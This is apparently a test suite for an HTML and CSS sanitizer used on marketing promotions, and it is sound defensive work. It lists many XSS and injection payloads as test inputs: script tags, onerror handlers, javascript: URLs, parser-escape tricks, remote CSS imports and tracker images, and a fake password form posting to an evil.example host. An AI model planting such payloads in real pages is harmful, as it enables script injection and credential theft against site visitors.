// The security regression suite for the promotion sanitizer (issue 44). Each case is an attack
// a designer's HTML or CSS could try; a failure here means hostile content could reach readers.
// Runs with the Convex tests in CI (`vp test`).
import { describe, expect, test } from 'vite-plus/test';
import { sources } from '../../../designs/mock/promotions/sources.generated';
import { maxSourceLength } from '../templateLimits';
import { sanitizePromotion, type Removal } from './index';
import { srcsetUrls } from './urls';

function clean(html: string, css = '') {
	const result = sanitizePromotion({ html, css });
	if (!result.ok) throw new Error(result.reason);
	return result;
}
const html = (source: string) => clean(source).html;
const css = (source: string) => clean('', source).css;
const removedWhat = (removed: Removal[]) => removed.map((r) => r.what);

describe('scripts', () => {
	test.each([
		'<script>alert(1)</script>',
		'<SCRIPT SRC="https://evil.example/x.js"></SCRIPT>',
		'<scr<script>ipt>alert(1)</script>',
		'<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
		'<template><script>alert(1)</script></template>'
	])('%s leaves no script and no handler', (source) => {
		const out = html(source);
		expect(out).not.toMatch(/<script/i);
		expect(out).not.toMatch(/onerror/i);
	});

	test('a script is reported with its line', () => {
		const { removed } = clean('<p>Hi</p>\n<script>alert(1)</script>');
		const source = '<p>Hi</p>\n<script>alert(1)</script>';
		expect(removed).toEqual([
			{
				where: 'html',
				kind: 'markup',
				line: 2,
				from: source.indexOf('<script>'),
				to: source.length,
				what: '<script>',
				reason: 'scripts can’t run in a promotion'
			}
		]);
	});
});

describe('event handlers', () => {
	test.each([
		['<img src="https://a.example/x.png" onerror="alert(1)">', 'onerror'],
		['<p ONCLICK="alert(1)">Hi</p>', 'onclick'],
		['<a href="https://a.example" onmouseover=alert(1)>x</a>', 'onmouseover'],
		['<div onanimationstart="alert(1)" style="animation: x 1s">x</div>', 'onanimationstart']
	])('%s loses %s and keeps the element', (source, handler) => {
		const { html: out, removed } = clean(source);
		expect(out).not.toMatch(/\son[a-z]+=/i);
		expect(removedWhat(removed).some((what) => what.startsWith(handler))).toBe(true);
	});
});

describe('URLs', () => {
	test.each([
		'javascript:alert(1)',
		'JaVaScRiPt:alert(1)',
		' javascript:alert(1)',
		'java\tscript:alert(1)',
		'&#106;avascript:alert(1)',
		'&#x6A;avascript:alert(1)',
		'vbscript:msgbox(1)',
		'data:text/html,<script>alert(1)</script>',
		'http://plain.example',
		'//protocol-relative.example',
		'/relative',
		'#fragment',
		'mailto:someone@example.com'
	])('a link to %s is removed', (url) => {
		const out = html(`<a href="${url}">Shop</a>`);
		expect(out).toBe('<a>Shop</a>');
	});

	test('an https link stays, and gains rel', () => {
		expect(html('<a href="https://shop.example/autumn?a=1&amp;b=2" target="_self">Shop</a>')).toBe(
			'<a href="https://shop.example/autumn?a=1&amp;b=2" rel="noopener noreferrer">Shop</a>'
		);
	});

	test('images may be https: or data: images, and nothing else', () => {
		expect(html('<img src="https://cdn.example/a.png" alt="A">')).toBe(
			'<img src="https://cdn.example/a.png" alt="A">'
		);
		expect(html('<img src="data:image/png;base64,iVBORw0KGgo=">')).toBe(
			'<img src="data:image/png;base64,iVBORw0KGgo=">'
		);
		expect(html('<img src="http://cdn.example/a.png">')).toBe('<img>');
		expect(html('<img src="javascript:alert(1)">')).toBe('<img>');
		expect(html('<img src="data:text/html;base64,PHNjcmlwdD4=">')).toBe('<img>');
		expect(html('<blockquote cite="javascript:alert(1)">Q</blockquote>')).toBe(
			'<blockquote>Q</blockquote>'
		);
	});

	test('every image in a srcset is checked, including after a data: URL’s comma', () => {
		expect(srcsetUrls('data:image/png;base64,AA== 1x, https://cdn.example/b.png 2x')).toEqual([
			'data:image/png;base64,AA==',
			'https://cdn.example/b.png'
		]);
		expect(html('<img srcset="https://cdn.example/a.png 1x, https://cdn.example/b.png 2x">')).toBe(
			'<img srcset="https://cdn.example/a.png 1x, https://cdn.example/b.png 2x">'
		);
		expect(html('<img srcset="https://cdn.example/a.png 1x, javascript:alert(1) 2x">')).toBe(
			'<img>'
		);
		expect(html('<picture><source srcset="http://cdn.example/a.png"></picture>')).toBe(
			'<picture><source></picture>'
		);
	});
});

describe('embedded documents, forms and foreign content', () => {
	test.each([
		'<iframe src="https://evil.example"></iframe>',
		'<iframe srcdoc="<script>alert(1)</script>"></iframe>',
		'<object data="https://evil.example/x.swf"></object>',
		'<embed src="https://evil.example/x.swf">',
		'<frameset><frame src="https://evil.example"></frameset>'
	])('%s is removed whole', (source) => {
		expect(html(`<p>Before</p>${source}<p>After</p>`)).toBe('<p>Before</p><p>After</p>');
	});

	test('a form is unwrapped and its controls removed, keeping the words', () => {
		const { html: out, removed } = clean(
			'<form action="https://evil.example/steal" method="post"><label>Password <input type="password" name="p"></label><button>Sign in</button></form>'
		);
		expect(out).toBe('Password ');
		expect(removedWhat(removed)).toEqual(['<input>', '<label>', '<button>', '<form>']);
	});

	test('inline SVG and MathML are removed with what they hold', () => {
		expect(html('<svg><script>alert(1)</script><a href="javascript:alert(1)">x</a></svg>')).toBe(
			''
		);
		expect(html('<math><mtext><img src=x onerror=alert(1)></mtext></math>')).toBe('');
	});

	test('document-level tags in the body are removed', () => {
		const out = html(
			'<meta http-equiv="refresh" content="0;url=https://evil.example"><base href="https://evil.example/"><link rel="stylesheet" href="https://evil.example/x.css"><style>p{}</style><title>x</title><p>Hi</p>'
		);
		expect(out).toBe('<p>Hi</p>');
	});

	test('comments and unknown elements go; text stays', () => {
		expect(html('<!-- note --><custom-card class="x"><p>Hi</p></custom-card>')).toBe('<p>Hi</p>');
	});
});

// Since parse5 8.1, attribute values are serialized with `<` and `>` escaped too, as the HTML
// standard now asks, so markup inside an attribute stays inert even outside a parser.
describe('markup that tries to escape the parse', () => {
	test.each([
		[
			'<p title="</p><script>alert(1)</script>">x</p>',
			'<p title="&lt;/p&gt;&lt;script&gt;alert(1)&lt;/script&gt;">x</p>'
		],
		['<p>a</p></div></body></html><script>alert(1)</script>', '<p>a</p>'],
		['<textarea><img src=x onerror=alert(1)></textarea>', ''],
		[
			'<table><tr><td>a</td></tr><script>alert(1)</script></table>',
			'<table><tbody><tr><td>a</td></tr></tbody></table>'
		]
	])('%s', (source, expected) => {
		const out = html(source);
		expect(out).toBe(expected);
		// Re-parsing the output finds nothing new: the serializer escaped what needed escaping.
		expect(html(out)).toBe(out);
	});

	test('a <pre> keeps its leading blank line through any number of passes', () => {
		const out = html('<pre>\n\nx</pre>');
		expect(out).toBe('<pre>\n\nx</pre>');
		expect(html(out)).toBe(out);
	});

	test('an attribute value can’t become markup', () => {
		const out = html('<p title="&quot;><script>alert(1)</script>">x</p>');
		expect(out).toBe('<p title="&quot;&gt;&lt;script&gt;alert(1)&lt;/script&gt;">x</p>');
		expect(html(out)).toBe(out);
		expect(clean(out).removed).toEqual([]);
	});
});

describe('attributes', () => {
	test('only allowed attributes stay', () => {
		expect(
			html(
				'<div class="a" id="b" data-x="1" aria-label="c" role="note" formaction="https://e.example" srcdoc="x" contenteditable tabindex="1">x</div>'
			)
		).toBe('<div class="a" id="b" data-x="1" aria-label="c" role="note">x</div>');
	});

	test('a style attribute is sanitized as CSS', () => {
		expect(
			html(
				'<div style="color: red; background: url(javascript:alert(1)); behavior: url(x.htc)">x</div>'
			)
		).toBe('<div style="color:red">x</div>');
		expect(html('<div style="background:url(https://cdn.example/a.png)">x</div>')).toBe(
			'<div style="background:url(https://cdn.example/a.png)">x</div>'
		);
		expect(html('<div style="background:url(http://tracker.example/p.gif)">x</div>')).toBe(
			'<div>x</div>'
		);
	});
});

describe('CSS', () => {
	test.each([
		'@import url("https://evil.example/x.css");',
		"@import 'https://evil.example/x.css';",
		'@IMPORT url(https://evil.example/x.css);',
		'@\\69mport url(https://evil.example/x.css);',
		'@namespace svg url(http://www.w3.org/2000/svg);',
		'@-moz-document url-prefix() { p { color: red } }'
	])('%s is removed', (source) => {
		const out = css(`${source}\np { color: red }`);
		expect(out).toBe('p{color:red}');
	});

	test('@import is reported with its line', () => {
		expect(clean('', 'p { color: red }\n@import url(https://evil.example/x.css);').removed).toEqual(
			[
				{
					where: 'css',
					kind: 'style',
					line: 2,
					from: 17,
					to: 57,
					what: '@import',
					reason: 'stylesheets can’t load other stylesheets'
				}
			]
		);
	});

	test('remote fonts are removed; embedded fonts stay', () => {
		expect(
			css(
				'@font-face { font-family: X; src: url(https://fonts.example/x.woff2) format("woff2") } p { font-family: X }'
			)
		).toBe('@font-face{font-family:X}p{font-family:X}');
		expect(css('@font-face { font-family: X; src: url(data:font/woff2;base64,AAAA) }')).toBe(
			'@font-face{font-family:X;src:url(data:font/woff2;base64,AAAA)}'
		);
	});

	test.each([
		'p { background: url(javascript:alert(1)) }',
		'p { background: url("http://tracker.example/p.gif") }',
		'p { background: u\\72l(http://tracker.example/p.gif) }',
		'p { background-image: image-set("http://tracker.example/p.gif" 1x) }',
		'p { --bg: url(http://tracker.example/p.gif); background: var(--bg) }',
		'p { --bg: u\\72l(http://tracker.example/p.gif) }',
		'p { width: expression(alert(1)) }',
		'p { behavior: url(x.htc) }',
		'p { -moz-binding: url(https://evil.example/x.xml#x) }'
	])('%s loses the declaration', (source) => {
		const out = css(source);
		expect(out).not.toMatch(/tracker|javascript|expression|behavior|binding|evil/i);
	});

	test('https and data: images stay', () => {
		expect(css('p { background: url(https://cdn.example/a.png) }')).toBe(
			'p{background:url(https://cdn.example/a.png)}'
		);
		expect(css('p { background: url("data:image/svg+xml;utf8,<svg/>") }')).not.toContain('<');
	});

	test('CSS can’t close the <style> element it is placed in', () => {
		const out = css('p::after { content: "</style><script>alert(1)</script>" }');
		expect(out).not.toContain('<');
		expect(out).toContain('\\3c /style>');
	});
});

describe('interactive slots (ADR-004)', () => {
	function interactive(source: string) {
		const result = sanitizePromotion({ html: source, css: '' }, { slots: true });
		if (!result.ok) throw new Error(result.reason);
		return result;
	}

	test('a static promotion unwraps a slot like any element not in the policy', () => {
		const result = clean('<p>A</p><unicorn-slot>B</unicorn-slot>');
		expect(result.html).toBe('<p>A</p>B');
		expect(result.slots).toBe(0);
	});

	test('an interactive promotion keeps empty slots, in order, and counts them', () => {
		const result = interactive(
			'<h1>Sale</h1><unicorn-slot></unicorn-slot><div><unicorn-slot></unicorn-slot></div>'
		);
		expect(result.html).toBe(
			'<h1>Sale</h1><unicorn-slot></unicorn-slot><div><unicorn-slot></unicorn-slot></div>'
		);
		expect(result.slots).toBe(2);
		expect(result.removed).toEqual([]);
	});

	test('a slot loses every attribute, so the runtime can read nothing from it', () => {
		const result = interactive(
			'<unicorn-slot id="config" class="x" data-props=\'{"a":1}\' onclick="x()" style="color:red"></unicorn-slot>'
		);
		expect(result.html).toBe('<unicorn-slot></unicorn-slot>');
		expect(removedWhat(result.removed)).toEqual([
			'id on <unicorn-slot>',
			'class on <unicorn-slot>',
			'data-props on <unicorn-slot>',
			'onclick on <unicorn-slot>',
			'style on <unicorn-slot>'
		]);
	});

	test('a slot is emptied, including a self-closed one that swallowed what follows', () => {
		const result = interactive(
			'<unicorn-slot><template x-data="{}"><p>Hi</p></template></unicorn-slot><unicorn-slot/><p>After</p>'
		);
		expect(result.html).toBe('<unicorn-slot></unicorn-slot><unicorn-slot></unicorn-slot>');
		expect(result.slots).toBe(2);
		expect(removedWhat(result.removed)).toEqual([
			'the content of <unicorn-slot>',
			'the content of <unicorn-slot>'
		]);
	});

	test('a slot inside content that is removed is not counted', () => {
		const result = interactive(
			'<script><unicorn-slot></unicorn-slot></script><svg><unicorn-slot></unicorn-slot></svg><unicorn-slot></unicorn-slot>'
		);
		expect(result.html).toBe('<unicorn-slot></unicorn-slot>');
		expect(result.slots).toBe(1);
	});

	test('a slot stays empty through any number of passes', () => {
		const once = interactive('<p><unicorn-slot>x</unicorn-slot></p>').html;
		expect(interactive(once).html).toBe(once);
	});
});

describe('size', () => {
	test('oversized HTML or CSS is refused before parsing', () => {
		const result = sanitizePromotion({ html: 'x'.repeat(maxSourceLength + 1), css: '' });
		expect(result).toEqual({
			ok: false,
			reason: 'The HTML is 200,001 characters; the limit is 200,000.'
		});
		expect(sanitizePromotion({ html: '', css: 'x'.repeat(maxSourceLength + 1) }).ok).toBe(false);
	});

	test('output that escaping makes too large is refused', () => {
		const result = sanitizePromotion({ html: '&'.repeat(maxSourceLength), css: '&'.repeat(1) });
		// 200,000 "&" become 1,000,000 bytes of "&amp;".
		expect(result.ok).toBe(false);
	});
});

describe('reviewed promotions', () => {
	test.each(Object.keys(sources))(
		'%s passes unchanged in substance, and again unchanged',
		(name) => {
			const source = sources[name as keyof typeof sources];
			const once = clean(source.html, source.css);
			expect(once.removed).toEqual([]);
			// Visible text is the same.
			const text = (markup: string) =>
				markup
					.replace(/<[^>]+>/g, '')
					.replace(/\s+/g, ' ')
					.trim();
			expect(text(once.html)).toBe(text(source.html));
			// Sanitizing sanitized output changes nothing.
			const twice = clean(once.html, once.css);
			expect(twice).toEqual(once);
		}
	);
});
